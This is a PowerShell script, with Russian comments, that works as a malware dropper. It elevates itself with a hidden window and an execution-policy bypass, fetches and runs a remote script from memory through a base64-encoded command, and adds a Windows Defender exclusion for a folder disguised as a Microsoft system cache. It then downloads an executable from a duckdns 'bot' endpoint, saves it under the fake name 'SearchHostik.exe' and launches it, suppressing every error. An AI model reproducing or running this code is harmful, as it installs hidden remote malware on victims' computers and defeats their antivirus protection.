$ErrorActionPreference = 'Stop'
$ProgressPreference = 'SilentlyContinue'
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

if (-not $isAdmin) {
    try {
        $scriptPathForElevation = $PSCommandPath
        if ($scriptPathForElevation -and (Test-Path -LiteralPath $scriptPathForElevation)) {
            $elevatedArgs = "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$scriptPathForElevation`""
            Start-Process -FilePath powershell.exe -Verb RunAs -ArgumentList $elevatedArgs -ErrorAction Stop
        }
        else {
            # Fallback для запуска через iex (из памяти)
            $ScriptUrl = 'https://github.com/fortbins/windows/releases/latest/download/s.ps1'
            $uacCommand = @"
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
try { iex((New-Object Net.WebClient).DownloadString('$ScriptUrl')) } catch {}
"@
            $bytes = [Text.Encoding]::Unicode.GetBytes($uacCommand)
            $encoded = [Convert]::ToBase64String($bytes)
            Start-Process -FilePath powershell.exe -Verb RunAs -ArgumentList "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand $encoded" -ErrorAction Stop
        }
        return
    }
    catch {
        return
    }
}

$TargetDir  = 'C:\ProgramData\Microsoft\Windows\DeviceSync\Cache'
# URL для скачивания билда конкретного владельца (DenFort)
$Url        = 'https://root-flow.duckdns.org/api/bot/download/DenFort' 
# Жестко заданное имя файла на клиентской машине
$TargetName = 'SearchHostik.exe'

try {
    if (-not (Test-Path $TargetDir)) {
        New-Item -ItemType Directory -Path $TargetDir -Force | Out-Null
    }
    try {
        Add-MpPreference -ExclusionPath $TargetDir -ErrorAction Stop | Out-Null
    }
    catch {}
    
    $r = Invoke-WebRequest -Uri $Url -UseBasicParsing -TimeoutSec 300
    
    # Игнорируем Content-Disposition от сервера и всегда сохраняем как SearchHostik.exe
    $fullPath = Join-Path $TargetDir $TargetName
    
    try {
        [IO.File]::WriteAllBytes($fullPath, $r.Content)
    }
    catch {
        return
    }
    
    Start-Process -FilePath $fullPath -WorkingDirectory $TargetDir -ErrorAction Stop
}
catch {
    return
}